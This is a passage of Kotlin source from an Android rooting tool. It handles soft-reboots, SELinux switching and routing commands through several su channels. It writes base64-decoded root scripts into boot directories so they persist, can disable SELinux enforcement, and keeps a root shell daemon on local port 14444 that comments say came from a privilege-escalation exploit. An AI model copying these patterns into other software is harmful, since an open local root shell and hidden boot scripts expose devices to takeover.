                        "n=${'$'}{d##*/}; case \"${'$'}n\" in zygisksu|zygisk_lsposed) ;; *) echo \"${'$'}n\";; esac; done",
                    6_000
                )
            }.getOrNull()?.let { (it.stdout + it.stderr).trim() }.orEmpty()
            if (otherPending.isNotEmpty()) {
                val names = otherPending.lineSequence().filter { it.isNotBlank() }.joinToString(",")
                logSink?.invoke("SOFT_REBOOT_OTHER_PENDING_MODULES: $names -> 改用 ksud soft-reboot 完整应用全部模块")
                // 不 return：继续走下方 ksud soft-reboot（已清 watchdog + 将装 service.d 自愈脚本）
            } else {
                runCatching {
                    val b64 = Base64.encodeToString(
                        ZN_ACTIVATE_SCRIPT.toByteArray(Charsets.UTF_8), Base64.NO_WRAP
                    )
                    softSu(
                        "echo '$b64' | base64 -d > /data/local/tmp/han_zn_activate.sh && " +
                            "chmod 755 /data/local/tmp/han_zn_activate.sh; " +
                            "setsid sh /data/local/tmp/han_zn_activate.sh </dev/null >/dev/null 2>&1 &",
                        10_000
                    )
                }.onSuccess { logSink?.invoke("ZN_ZYGOTE_ACTIVATE_LAUNCHED pending=$znPending") }
                    .onFailure { logSink?.invoke("ZN_ZYGOTE_ACTIVATE_LAUNCH_FAILED: ${it.message}") }
                return@runCatching Unit
            }
        } else {
            logSink?.invoke("SOFT_REBOOT_ZN_STATE: module=0 (ZN 模块未安装，走 ksud soft-reboot)")
        }
        // 电源菜单的软重启仅保留删除看门狗（上方 clearWatchdog）与 ksud soft-reboot：
        // 安装其他模块后由 KSU 自行应用并拉起模块 service，App 不再额外挂看门狗或拉 lsp，
        // 避免重复拉起 lsp 与模块 service 冲突导致硬重启。
        if (fromPowerMenu) {
            val pr = softSu("/data/adb/ksu/bin/ksud soft-reboot", 30_000)
            val pt = (pr.stdout + pr.stderr).trim()
            logSink?.invoke("POWER_SOFT_REBOOT: exit=${pr.exitCode} ${pt.take(160)}")
            if (pt.contains("No such file", ignoreCase = true) ||
                pt.contains("not found", ignoreCase = true) ||
                pt.contains("Failed to set property", ignoreCase = true) ||
                pr.exitCode == 126 || pr.exitCode == 127
            ) {
                throw IllegalStateException("软重启失败：$pt".ifBlank { "ksud soft-reboot exit=${pr.exitCode}" })
            }
            return@runCatching Unit
        }
        // 软重启会重启 userspace，root_payload/14444 随之被杀；先挂一个 root 看门狗脚本，
        // 等 boot_completed 重新变 1 后自动拉起 root_payload --serve，让软重启回来后
        // 内置 han_su 立即可用（不依赖 Shizuku binder 或 KernelSU allowlist）。
        runCatching {
            val b64 = Base64.encodeToString(
                POST_SOFT_REBOOT_WATCHDOG.toByteArray(Charsets.UTF_8), Base64.NO_WRAP
            )
            softSu(
                "echo '$b64' | base64 -d > /data/local/tmp/han_post_sr_watchdog.sh && " +
                    "chmod 755 /data/local/tmp/han_post_sr_watchdog.sh; " +
                    "setsid sh /data/local/tmp/han_post_sr_watchdog.sh </dev/null >/dev/null 2>&1 &",
                10_000
            )
        }.onSuccess { logSink?.invoke("POST_SR_WATCHDOG_LAUNCHED") }
            .onFailure { logSink?.invoke("POST_SR_WATCHDOG_LAUNCH_FAILED: ${it.message}") }
        // userspace 软重启会杀掉所有非 init 进程（setsid 看门狗也会被杀），因此额外写一份
        // KernelSU service.d 脚本：ksud 在软重启后的 service 阶段会以 root 重新执行它，
        // 自动把 root_payload --serve 拉回来，保证软重启后内置 han_su 可用。
        runCatching {
            val b64 = Base64.encodeToString(
                SERVICE_D_SCRIPT.toByteArray(Charsets.UTF_8), Base64.NO_WRAP
            )
            softSu(
                "mkdir -p /data/adb/service.d /data/adb/post-fs-data.d && " +
                    "echo '$b64' | base64 -d > /data/adb/service.d/han_root_payload.sh && " +
                    "cp /data/adb/service.d/han_root_payload.sh /data/adb/post-fs-data.d/han_root_payload.sh && " +
                    "chmod 755 /data/adb/service.d/han_root_payload.sh /data/adb/post-fs-data.d/han_root_payload.sh",
                10_000
            )
        }.onSuccess { logSink?.invoke("SERVICE_D_INSTALLED (service.d + post-fs-data.d)") }
            .onFailure { logSink?.invoke("SERVICE_D_INSTALL_FAILED: ${it.message}") }
        val r = softSu("/data/adb/ksu/bin/ksud soft-reboot", 30_000)
        val text = (r.stdout + r.stderr).trim()
        logSink?.invoke("SOFT_REBOOT: exit=${r.exitCode} ${text.take(160)}")
        if (text.contains("No such file", ignoreCase = true) ||
            text.contains("not found", ignoreCase = true) ||
            text.contains("Failed to set property", ignoreCase = true) ||
            r.exitCode == 126 || r.exitCode == 127
        ) {
            throw IllegalStateException("软重启失败：$text".ifBlank { "ksud soft-reboot exit=${r.exitCode}" })
        }
        // 【2026-12-27 16:36 实测修正】ksud soft-reboot 下发后 framework stop/start 有约 24s
        // 窗口，App 进程可能短暂存活；不能仅凭「代码继续执行到此处」就判定未生效并弹拦截窗，
        // 否则会出现「弹窗提示拦截、但设备实际已正常软重启」的矛盾。命令已成功下发即视为完成。
        Unit
    }

    /**
     * 检测软重启前 WiFi 是否就绪（开关开 + 驱动 ok），只读不改系统。
     * 【坑 2026-12-23】真机实测规律：软重启前 WiFi 关着 / 未连接（driver=unloaded、
     * cnss/mhi 已 shutdown）→ 软重启只重启 userspace、内核状态机停在半 teardown，
     * 之后重开 WiFi 会 -110 超时死锁，需完整重启恢复；反之 WiFi 就绪 → 软重启后正常。
     * 本函数只返回检测结果供 UI 弹窗提示，【绝不】阻止重启、也绝不 svc wifi enable：
     * 用户执意继续时不阻拦。检测失败时返回 true（不拦），交由 UI 决定是否提示。
     */
    fun isWifiSafeBeforeSoftRestart(): Boolean {
        val script = """
            echo WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null)
            echo WIFI_DRV=${'$'}(getprop wlan.driver.status 2>/dev/null)
        """.trimIndent()
        val r = runCatching { execSu(script, 8_000) }.getOrNull() ?: return true
        val out = (r.stdout + r.stderr).trim()
        logSink?.invoke("WIFI_BEFORE_RESTART: $out")
        // 只有真正读到两项检测结果才算有效判定；su 不可用 / 脚本没跑起来（如 exit=127
        // su: inaccessible or not found）时按「无法判断」放行，绝不误弹「WiFi 未开启」。
        // 此时真正的软重启会因无 su 通道失败并给出 Root 授权引导，才是正确的提示。
        if (!out.contains("WIFI_ON=") || !out.contains("WIFI_DRV=")) return true
        val wifiOn = Regex("""WIFI_ON=([^\r\n]*)""").find(out)?.groupValues?.get(1)?.trim().orEmpty()
        val drv = Regex("""WIFI_DRV=([^\r\n]*)""").find(out)?.groupValues?.get(1)?.trim().orEmpty()
        // 【2026-12-27】14444 的 shell 域下 `settings get global wifi_on` 可能返回
        // `cmd: Failure calling service settings: Failed transaction`，明明 WiFi 开着却误判为关闭。
        // 此时以驱动状态为准：驱动 ok 即视为安全，不弹 WiFi 风险窗；只有明确读到 0 或驱动非 ok 才提示。
        if (wifiOn == "1" || (wifiOn != "0" && drv == "ok")) return true
        return false
    }

    /**
     * 对齐 magic-v2 / KernelSU-Next 的时序：必须在完整 late-load（ko 初始化 + ksud late-load
     * 的挂载命名空间切换、/data/adb/ksud 重装、feature/sepolicy 初始化）与 su 就绪之后，
     * 才把 SELinux 切回 Enforcing。
     * 【实测教训 2026-12-26】不能把 setenforce(true) 编进 ko 的 kernelsu_init() late-load 末尾：
     * magic-v2 是 ksud late-load 自己加载 ko（当时已在 u:r:ksu:s0 且随后继续 install/feature），
     * 而 HAN Root 是从 u:r:ueventd:s0 的 14444 shell insmod，ko 内提前关门会让 su_compat 与
     * 14444 一起失效、收尾 clearWatchdog 失败。故 ko 保持 Honor 原版 Permissive，关门放在此处，
     * 由前置/后置 su 实测保证时序，并保留网络异常自动回退。
     *
     * App 侧这里做「验证 + 切 Enforcing + 兜底」：
     * - 前置硬门：走 execSu()（insmod 带 allow_shell=1，uid 2000 立即放行；本地 su 优先、
     *   Shizuku 兜底），不依赖 App 自身 UID 的 allowlist task_work 异步填充。
     * - 绝不在 root shell 里嵌套 su（uid=0 不在 allowlist，嵌套调用必然失败）。
     * - 切回 Enforcing 后再用 su 复验；仿照 magic-v2 只进 Enforcing，绝不写回 Permissive。
     * - 记录网络与 tcontext=unlabeled 审计增量；绝不碰 WiFi 开关。
     */
    fun restoreSelinuxEnforcing(enforce: Boolean = true): String {
        return try {
            // 【2026-12-26 17:28 实测】ksud late-load 的 allowlist / su_compat 生效可能比
            // loadKo 的 40s 窗口晚数分钟（17:22:13 仍 inaccessible，17:28:46 才出现
            // sys_execve su found）。这里最多再等 180s，期间每 15s 报一次进度；
            // 一旦 su 就绪就立刻切 Enforcing，而不是 40s 一到就永久放弃。
            // 【2026-12-26 17:51 实测】insmod 带 allow_shell=1 后，uid 2000（Shizuku/adb shell）
            // 的 su 已立刻可用（[6/7] SU_VERIFIED=1），但 App 自身 uid 10332 仍需等
            // ksu_load_allow_list 的 init task_work 异步填充，实测白等 180s。
            // 因此前置/后置校验只走 KernelSU su 本身（本地 /system/bin/su 优先、Shizuku su 兜底），
            // 绝不能再走 execSu()：它会优先走 14444 han_su，旧 root_payload 的 uid=0 会被误判成
            // KSU su 已就绪（LGE-AN00 实机日志：loadKo 已报 SU_VERIFIED=0，这里又用 han_su
            // id -u 拿到 0，把界面误标成「成功」）。
            var pre: ExecResult? = null
            var preUid = ""
            for (i in 0 until 20) {
                pre = runCatching { probeKsuSu(8_000) }.getOrNull()
                preUid = pre?.stdout?.trim().orEmpty()
                if (pre != null) break
                if (i > 0 && i % 5 == 0) {
                    logSink?.invoke("ENFORCING_RESTORE: 等待 su 就绪 ${i * 3}s SU_PRE=$preUid")
                }
                Thread.sleep(3000)
            }
            if (pre == null) {
                val out = "SU_VERIFIED=0 SKIP_ENFORCING_SU_NOT_READY SU_PRE=$preUid"
                logSink?.invoke("ENFORCING_RESTORE: $out")
                return out
            }
            // su 已在收尾等待窗口内实测就绪，允许 UI 标记已 Root
            lastLoadKoSuOk = true
            val script = """
                if [ -f /data/local/tmp/han_selinux_guard.pid ]; then
                    OLD=${'$'}(cat /data/local/tmp/han_selinux_guard.pid 2>/dev/null)
                    [ -n "${'$'}OLD" ] && kill "${'$'}OLD" 2>/dev/null
                    rm -f /data/local/tmp/han_selinux_guard.pid 2>/dev/null
                fi
                pkill -f 'han_selinux_[g]uard.sh' 2>/dev/null
                AVC_BEFORE=${'$'}(dmesg 2>/dev/null | grep -c 'tcontext=unlabeled')
                SELINUX_MODE=${if (enforce) "ENFORCING" else "PERMISSIVE"}
                BEFORE=${'$'}(getenforce 2>/dev/null)
                if [ "${'$'}SELINUX_MODE" = "ENFORCING" ]; then
                    if [ "${'$'}BEFORE" != "Enforcing" ]; then
                        setenforce 1 2>/dev/null
                        if [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" != "1" ]; then
                            echo 1 > /sys/fs/selinux/enforce 2>/dev/null
                        fi
                    fi
                else
                    setenforce 0 2>/dev/null
                fi
                sleep 1
                AFTER=${'$'}(getenforce 2>/dev/null)
                AVC_AFTER=${'$'}(dmesg 2>/dev/null | grep -c 'tcontext=unlabeled')
                PING=$(ping -c 2 -W 2 223.5.5.5 >/dev/null 2>&1 && echo OK || echo FAIL)
                DEFNET=$(dumpsys connectivity 2>/dev/null | grep -m1 'Active default network' | tr -d '\r')
                CTX=$(cat /proc/self/attr/current 2>/dev/null)
                echo SU_PRECHECK_OK
                echo SELINUX_MODE=${'$'}SELINUX_MODE
                echo BEFORE_ENFORCE=${'$'}BEFORE
                echo AFTER_ENFORCE=${'$'}AFTER
                echo SELF_CTX=${'$'}CTX
                echo PING_IP=${'$'}PING
                echo DEFAULT_NET=${'$'}{DEFNET:-NONE}
                echo UNLABELED_AVC_DELTA=${'$'}((AVC_AFTER - AVC_BEFORE))
                echo ENFORCING_RESTORE_DONE
            """.trimIndent()
            // 脚本必须走 KernelSU su（skipHanSu），避免 insmod 后已失联/无权限的 ueventd 域
            // 14444 守护把 clearWatchdog / setenforce 一起拖死。
            val r = execSu(script, 20_000, skipHanSu = true)
            val out = (r.stdout + r.stderr).trim()
            val post = runCatching { probeKsuSu(8_000) }.getOrNull()
            val suPost = post?.stdout?.trim().orEmpty()
            val sb = StringBuilder(out)
            sb.append('\n').append("SU_REEXEC=$suPost")
            // 仿照 magic-v2：全程只进 Enforcing，绝不写 /sys/fs/selinux/enforce=0，
            // su 复验或网络异常只记录诊断行，不回退宽容模式。
            if (post == null) {
                sb.append('\n').append("WARN_ENFORCING_SU_REEXEC_FAILED")
            }
            if (out.contains("PING_IP=FAIL")) {
                sb.append('\n').append("WARN_ENFORCING_PING_FAIL")
            }
            val result = sb.toString().trim()
            logSink?.invoke("ENFORCING_RESTORE: $result")
            result
        } catch (e: Throwable) {
            val msg = "SELINUX_RESTORE_ERR: ${e.message}"
            logSink?.invoke("ENFORCING_RESTORE: $msg")
            msg
        }
    }

    /** 电源命令即使 exit=0，也可能在 stdout 里打印 Failed to set property；必须识别为失败。 */
    private fun powerFailed(r: ExecResult): Boolean {
        val text = r.stdout + r.stderr
        return execDenied(r) || text.contains("Failed to set property", ignoreCase = true) ||
                text.contains("failed to set", ignoreCase = true) ||
                text.contains("operation not permitted", ignoreCase = true)
    }

    /**
     * 【2026-12-26 MAG-AN00 实测】这条机器上的 `setprop sys.powerctl reboot` 是静默空操作：
     * root(uid=0, u:r:ksu:s0) 执行 exit=0 且无任何输出，但 sys.powerctl 仍为空、设备不重启；
     * 连 adb shell(uid 2000) 执行 `setprop sys.powerctl test_probe` 也是 exit=0 而属性为空。
     * 旧实现把 setprop 的 exit=0 当成重启成功直接返回，用户看到「正在重启…」却永远不重启。
     * 现在改以 `/system/bin/reboot` 直接触发 reboot(RB_AUTOBOOT) 为主，并且每条命令下发后
     * 都核对 sys.powerctl / 进程掉线，确认生效才返回，未生效就继续降级下一条。
     */
    private fun issuePower(flag: String, powerctl: String) {
        val rebootCmd = "reboot$flag".trim()
        var lastError = ""
        var powerctlSet = false

        val attempts: List<Pair<String, () -> ExecResult?>> = listOf(
            "su:reboot" to { runCatching { execSu("/system/bin/$rebootCmd", 8_000) }.getOrNull() },
            "su:setprop" to { runCatching { execSu("/system/bin/setprop sys.powerctl $powerctl", 8_000) }.getOrNull() },
            "root:reboot" to { runCatching { execRoot("/system/bin/$rebootCmd", 8_000) }.getOrNull() },
            "root:setprop" to { runCatching { execRoot("/system/bin/setprop sys.powerctl $powerctl", 8_000) }.getOrNull() },
            "shell:reboot" to { runCatching { exec(rebootCmd, 8_000) }.getOrNull() },
            "shell:setprop" to { runCatching { exec("setprop sys.powerctl $powerctl", 8_000) }.getOrNull() }
        )
        for ((label, run) in attempts) {
            val r = run() ?: continue // 进程/服务在重启瞬间断开，视为已生效
            val text = (r.stdout + r.stderr).trim()
            logSink?.invoke("POWER_TRY: $label exit=${r.exitCode} ${text.take(160)}")
            if (powerFailed(r)) {
                lastError = text.ifBlank { "$label exit=${r.exitCode}" }
                continue
            }
            // exit=-1 且无输出：进程被内核重启直接掐断，等价于已生效
            if (r.exitCode < 0 && text.isEmpty()) return
            // exit=0 不等于真的重启：核对 sys.powerctl 是否真的被 init 接收
            val shizukuUp = shizukuAvailable()
            val prop = runCatching { exec("getprop sys.powerctl", 1_500).stdout.trim() }.getOrNull()
            if (prop == null) {
                if (shizukuUp) return
                continue
            }
            if (prop.equals(powerctl, true)) {
                powerctlSet = true
                Thread.sleep(1_500)
                val after = runCatching { exec("getprop sys.powerctl", 1_500).stdout.trim() }.getOrNull()
                if (after == null || after.isEmpty()) return
                continue
            }
            lastError = "命令未生效（$label exit=${r.exitCode}，sys.powerctl 为空）"
        }
        if (powerctlSet) return // 至少已把 powerctl 交给 init，交给系统完成重启
        throw IllegalStateException(lastError.ifBlank { "所有重启方式均失败" })
    }

    /**
     * 已 Root 时直接通过 root 通道拉起指定包名的 Launcher Activity。
     * 用于绕过 Android 11+ 包可见性限制（getLaunchIntentForPackage 返回 null）。
     */
    fun launchAppAsRoot(pkg: String): Boolean {
        val resolve = runCatching {
            execRoot("cmd package resolve-activity --brief $pkg", timeoutMs = 8_000)
        }.getOrNull()
        val component = ((resolve?.stdout ?: "") + (resolve?.stderr ?: ""))
            .lines()
            .map { it.trim() }
            .lastOrNull { it.contains("/") && !it.startsWith("priority=") }
        if (!component.isNullOrBlank()) {
            val r = runCatching {
                execRoot("cmd activity start-activity --user 0 -n $component", timeoutMs = 10_000)
            }.getOrNull()
            if (r != null && !execDenied(r)) return true
        }
        // 兜底：monkey 直接按包名启动
        val monkey = runCatching {
            execRoot("monkey -p $pkg -c android.intent.category.LAUNCHER 1", timeoutMs = 10_000)
        }.getOrNull() ?: return false
        val out = monkey.stdout + monkey.stderr
        return !execDenied(monkey) &&
            !out.contains("No activities found", ignoreCase = true) &&
            !out.contains("monkey aborted", ignoreCase = true)
    }

    /**
     * 独立 su 客户端：/data/local/tmp/han_su -c CMD。
     * 直连 143204 提权后的 127.0.0.1:14444 root 通道，不依赖 KernelSU su_compat /
     * allowlist 异步加载 / Shizuku 服务；服务端执行前尝试 setcon u:r:ksu:s0 以兼容 lspctl。
     */
    /**
     * 内置 han_su 的可执行路径。
     * 【2026-12-27 MAA-AN10 实测】App(uid 10332) 在 Enforcing 下无法执行 /data/local/tmp/han_su
     * （shell_data_file 对 untrusted_app 无 execute 权限，ProcessBuilder 直接 EACCES；
     * 之前能走内置 su 是因为当时 SELinux 还停在 Permissive）。因此优先执行随 APK 解压到
     * nativeLibraryDir 的 libhan_su.so（apk_data_file 域允许 execute），/data/local/tmp/han_su 仅作兜底。
     */
    private fun hanSuPath(): String {
        val native = runCatching {
            appCtx?.applicationInfo?.nativeLibraryDir?.let { File(it, "libhan_su.so") }
        }.getOrNull()
        if (native != null && native.exists() && native.canExecute()) return native.absolutePath
        return HAN_SU
    }

    private fun execIndependentSu(cmd: String, timeoutMs: Int = 8_000, log: Boolean = true): ExecResult {
        val p = ProcessBuilder(hanSuPath(), "-c", cmd).redirectErrorStream(true).start()
        val out = StringBuilder()
        val reader = Thread {
            runCatching {
                BufferedReader(InputStreamReader(p.inputStream)).use { br ->
                    br.forEachLine { out.appendLine(it) }
                }
            }
        }
        reader.isDaemon = true
        reader.start()
        val finished = p.waitFor(timeoutMs.toLong(), java.util.concurrent.TimeUnit.MILLISECONDS)
        if (!finished) {
            try { p.destroy() } catch (_: Throwable) {}
            runCatching { reader.join(500) }
            hanSuUnavailableUntil = System.currentTimeMillis() + 5_000
            throw IllegalStateException("han_su 超时")
        }
        reader.join(1000)
        val r = ExecResult(p.exitValue(), out.toString(), "")
        if (log) logExec(cmd, r, "su:independent:han_su")
        // 只有真正连不上 14444 才短暂冷却；「no response」说明守护仍活着、只是单条命令偶发
        // 卡住，此时加冷却会在 Shizuku 停用时把后续命令全部误判为「无可用 Root 通道」。
        if (r.exitCode == 127 && (r.stdout + r.stderr).contains("cannot connect", ignoreCase = true)) {
            hanSuUnavailableUntil = System.currentTimeMillis() + 2_000
        }
        return r
    }

    /**
     * 三通道动态选择：独立 han_su（不依赖 KSU/Shizuku） → Shizuku su（allow_shell=1 立即放行）
     * → App 本地 su（uid 10332）。某条通道失效时自动降级到下一条，绝不写死单一依赖。
     */
    @Volatile
    private var preferredSuChannel: Int = -1 // -1=未知 0=han_su 1=Shizuku 2=本地 su
    @Volatile
    private var hanSuUnavailableUntil = 0L
    @Volatile
    private var hanSuReviveUntil = 0L

    /** 管理器拒绝给 HAN Root 授权时回调 UI：弹提示并跳转 KernelSU / SukiSU 管理器 */
    @Volatile var onSuAuthRequired: (() -> Unit)? = null
    @Volatile private var suAuthNotifyUntil = 0L

    private fun isSuAuthRejection(r: ExecResult): Boolean {
        if (r.exitCode == 0) return false
        val text = (r.stdout + r.stderr).trim()
        return text.contains("request rejected", ignoreCase = true) ||
            text.contains("not in the allowlist", ignoreCase = true) ||
            text.contains("su: permission denied", ignoreCase = true) ||
            text.contains("su: not allowed", ignoreCase = true) ||
            (text.startsWith("su:", ignoreCase = true) &&
                (text.contains("denied", ignoreCase = true) || text.contains("rejected", ignoreCase = true)))
    }

    private fun notifySuAuthRequired(reason: String) {
        val now = System.currentTimeMillis()
        if (now < suAuthNotifyUntil) return
        suAuthNotifyUntil = now + 15_000
        logSink?.invoke("SU_AUTH_REQUIRED: $reason")
        runCatching { onSuAuthRequired?.invoke() }
    }

    /**
     * 14444 root 守护（root_payload）掉线时，借已验证的 su 通道（Shizuku su 或本地 su）
     * 把它重新拉起，使独立 han_su 恢复。root_payload 只是个监听 127.0.0.1:14444 的
     * root shell 守护，不需要重新跑竞态提权；恢复后后续命令全程走内置 han_su，
     * 不再依赖 Shizuku 服务或 KernelSU allowlist。
     */
    private fun reviveHanSu(): Boolean {
        val now = System.currentTimeMillis()
        if (now < hanSuReviveUntil) return false
        hanSuReviveUntil = now + 30_000
        return ensureKsuContextDaemon()
    }

    /**
     * 把 14444 root 守护重建为 u:r:ksu:s0 域。
     * 【2026-12-27 MAG-AN00 实测】pwn_stage 拉起的 root_payload 处于 u:r:ueventd:s0，
     * Enforcing 下其 shell 子进程无法正常工作（han_su 读到 EOF 无 __HAN_SU_RC__，
     * 随后 accept 队列堆满、connect 卡死）；用 su -c（u:r:ksu:s0）重新拉起后完全正常。
     * 供一键 Root 收尾、修复 LSPosed 与兜底复活共用。
     */
    private val daemonLock = Any()
    @Volatile private var daemonRebuildUntil = 0L

    fun ensureKsuContextDaemon(): Boolean = synchronized(daemonLock) {
        val now = System.currentTimeMillis()
        if (now < daemonRebuildUntil) return false
        daemonRebuildUntil = now + 2_000
        // 【2026-12-27 MAG-AN00 14:59 实测】卡死的 u:r:ueventd:s0 守护不响应 SIGTERM，
        // 普通 pkill -x 杀不掉、仍占着 14444；新 root_payload bind 失败后只 sleep 不服务，
        // 而 su -c 返回 0 让旧逻辑误判重建成功。改为 SIGKILL + 等端口释放 + 实测 han_su id，
        // 失败再强杀重试一次；synchronized 防止 DONE 收尾与 reviveHanSu 并发互杀。
        fun rebuild(forceOnly: Boolean): Boolean {
            // 【2026-12-28 PGT-AN10 15:01~15:09 实测】杀旧守护与拉新守护必须在两条独立命令里执行：
            // 旧实现把 `pkill -9 -f '[r]oot_payload --serve'` 和 `setsid .../root_payload --serve`
            // 拼在同一条 `su -c` 中，pkill -f 会匹配到外层 sh -c 自身命令行里的
            // `root_payload --serve` 并把它 SIGKILL（exit=137），新守护根本没启动，
            // 导致 14444 一直连不上、han_su 每次探测卡满 8s，表现为修复 LSP 卡死。
            // 【2026-12-28 MAG-AN00 23:06 实测】本机 toybox `pkill -f <模式>` 连完全不匹配的模式
            // 都会把调用它的 su -c 自己 SIGKILL（模式串本身出现在 shell 命令行里），所以彻底不用 pkill -f。
            // 改为遍历 /proc/<pid>/cmdline 的第一个参数（可执行文件名）精确杀 root_payload，
            // 实机验证返回 0 且不会自杀；forceOnly 分支同样复用。
            val kill = """
                for p in /proc/[0-9]*; do
                  pid=${'$'}{p##*/}
                  IFS= read -r -d '' a0 < "${'$'}p/cmdline" 2>/dev/null || continue
                  case "${'$'}a0" in
                    */root_payload|root_payload) kill -TERM "${'$'}pid" 2>/dev/null ;;
                  esac
                done
                sleep 0.8
            """.trimIndent()
            val kill9 = kill.replace("kill -TERM", "kill -9")
            val killQuoted = kill.replace("'", "'\\''")
            val kill9Quoted = kill9.replace("'", "'\\''")
            var killR = runCatching { exec("su -c '$killQuoted'", 8_000) }.getOrNull()
            if (killR == null || killR.exitCode == 126 || killR.exitCode == 127) {
                val local = runCatching { execLocalRoot(kill, 8_000) }.getOrNull()
                if (local != null) killR = local
            }
            if (killR != null && killR.exitCode == 137) {
                logSink?.invoke("HAN_SU_REBUILD_KILL_SELF_KILLED")
                return false
            }
            // 【2026-12-31 MAG-AN00 实证】旧版 root_payload 的监听 fd 无 CLOEXEC，被后代
            // 进程继承后 SIGKILL 也无法释放 14444；新二进制已在子进程 close(l) 根治。
            // 这里仍校验端口释放：未释放先补 SIGKILL；仍无主 LISTEN 则中止重建，避免
            // 再拉起一个 bind 失败后 sleep 的空守护进程。
            val portWait = """
                i=0
                while [ ${'$'}i -lt 20 ]; do
                  grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null || break
                  sleep 0.1
                  i=${'$'}((i+1))
                done
                grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null && echo PORT_STILL_HELD || echo PORT_RELEASED
            """.trimIndent()
            val portR = runCatching { exec(portWait, 4_000) }.getOrNull()
            if (portR != null && (portR.stdout + portR.stderr).contains("PORT_STILL_HELD")) {
                logSink?.invoke("HAN_SU_REBUILD_PORT_STILL_HELD")
                runCatching { exec("su -c '$kill9Quoted'", 8_000) }
                val portR2 = runCatching { exec(portWait, 4_000) }.getOrNull()
                if (portR2 == null || !(portR2.stdout + portR2.stderr).contains("PORT_RELEASED")) {
                    logSink?.invoke("HAN_SU_REBUILD_PORT_LEAK_ABORT")
                    return false
                }
            }
            // pkill 退出码 1 表示「没有匹配进程」，同样算清理完成
            if (forceOnly) return killR != null && (killR.exitCode == 0 || killR.exitCode == 1)
            val launch = "setsid $PAYLOAD --serve </dev/null >/dev/null 2>/data/local/tmp/han_daemon_launch.log &"
            val quoted = launch.replace("'", "'\\''")
            // 【2026-12-29 PGT-AN00 11:20 提权成功后整机重启】原来这里无条件并行执行
            // `su -c 'setsid root_payload --serve &'` 和 `execLocalRoot(launch)`，
            // 会同时拉起两个 root_payload 抢 14444；在 [6/7] 的 ksud post-fs-data 尚未收敛时
            // 强杀旧守护 + 双份新守护叠加，易触发系统重启。改为只走一条通道：
            // su -c 成功就不再走本地 su，失败才用本地 su 兜底，后续仍用 han_su id 实测验证。
            val viaShizuku = runCatching { exec("su -c '$quoted'", 8_000) }.getOrNull()
            val viaOk = viaShizuku != null && viaShizuku.exitCode == 0 &&
                !(viaShizuku.stdout + viaShizuku.stderr).contains("not found", ignoreCase = true)
            val localRes = if (viaOk) null else runCatching { execLocalRoot(launch, 8_000) }
            val local = localRes?.getOrNull()
            val started = viaOk || (local != null && local.exitCode == 0)
            if (!started) {
                val localOut = local?.let { (it.stdout + it.stderr).take(120).replace('\n', ' ') }
                    ?: localRes?.exceptionOrNull()?.message?.take(120) ?: "exception"
                logSink?.invoke("HAN_SU_REBUILD_LAUNCH_FAIL: shizuku=${viaShizuku?.exitCode} local=${local?.exitCode} localOut=$localOut")
                return false
            }
            if (forceOnly) return true
            // 等 14444 真正进入 LISTEN（最多 2s）再探活，避免 400ms 盲等撞上 bind 未就绪
            val listenWait = """
                i=0
                while [ ${'$'}i -lt 20 ]; do
                  grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null && break
                  sleep 0.1
                  i=${'$'}((i+1))
                done
                grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null && echo LISTEN_OK || echo LISTEN_WAIT
            """.trimIndent()
            runCatching { exec(listenWait, 4_000) }.getOrNull()
                ?.takeIf { (it.stdout + it.stderr).contains("LISTEN_WAIT") }
                ?.let { logSink?.invoke("HAN_SU_REBUILD_LISTEN_WAIT") }
            for (i in 0..1) {
                val probe = runCatching { execIndependentSu("id", 3_000) }.getOrNull()
                if (probe != null && probe.exitCode == 0 &&
                    (probe.stdout + probe.stderr).contains("uid=0(root)")) {
                    hanSuUnavailableUntil = 0L
                    daemonRebuildUntil = 0L
                    preferredSuChannel = 0
                    logSink?.invoke("HAN_SU_REVIVED: 14444 root 守护已切换到 u:r:ksu:s0")
                    return true
                }
                val detail = probe?.let { "exit=${it.exitCode} ${(it.stdout + it.stderr).take(80)}" }
                    ?: "timeout(3s)"
                logSink?.invoke("HAN_SU_REBUILD_PROBE_FAIL: attempt=$i $detail")
                Thread.sleep(300)
            }
            return false
        }
        if (rebuild(false)) return true
        logSink?.invoke("HAN_SU_REBUILD_RETRY: 首次 SIGKILL 重建未通过 han_su id 验证")
        runCatching { rebuild(true) }
        return rebuild(false)
    }

    /** accept 用于需要特定输出的探测（如 lspctl status）：默认取第一条未被拒绝的通道结果；
     *  传入自定义判定后会继续遍历其他 su 通道，避免 u:r:ueventd:s0 的 14444 守护误判 LSP 未加载。 */
    private fun execSu(
        cmd: String,
        timeoutMs: Int = 8_000,
        accept: (ExecResult) -> Boolean = { !execDenied(it) },
        log: Boolean = true,
        skipHanSu: Boolean = false
    ): ExecResult {
        val quoted = cmd.replace("'", "'\\''")
        val shizukuOk = runCatching { shizukuAvailable() }.getOrDefault(false)
        val channels = mutableListOf<Int>()
        if (preferredSuChannel in 0..2) channels.add(preferredSuChannel)
        for (c in listOf(0, 1, 2)) if (c !in channels) channels.add(c)
        if (!shizukuOk) channels.remove(1)
        // PR #6 的 SELinux 恢复脚本必须绕开 14444 han_su，避免旧 ueventd 域守护拖死
        if (skipHanSu) channels.remove(0)
        if (System.currentTimeMillis() < hanSuUnavailableUntil) channels.remove(0)
        // 长命令前先对内置 14444 做 1.5s 快速探活：守护卡死时直接跳过，
        // 避免 45s 空等后才回退 Shizuku / 本地 su
        if (0 in channels && timeoutMs > 12_000 &&
            System.currentTimeMillis() >= hanSuUnavailableUntil) {
            val alive = runCatching {
                execIndependentSu("true", 1_500, log = false).exitCode == 0
            }.getOrDefault(false)
            if (!alive) {
                hanSuUnavailableUntil = System.currentTimeMillis() + 5_000
                channels.remove(0)
                logSink?.invoke("HAN_SU_HEALTH_SKIP: 内置 su 探活失败，自动回退 Shizuku/本地 su")
            }
        }
        var first: ExecResult? = null
        var fallback: ExecResult? = null
        var sawAuthRejection = false
        for (channel in channels) {
            val r = runCatching {
                when (channel) {
                    0 -> execIndependentSu(cmd,
                        minOf(timeoutMs, if (timeoutMs <= 8_000) 5_000 else 45_000), log = log)
                    1 -> exec("su -c '$quoted'", timeoutMs, log = log)
                    else -> execLocalRoot(cmd, timeoutMs, log = log)
                }
            }.getOrElse {
                if (channel == 0) {
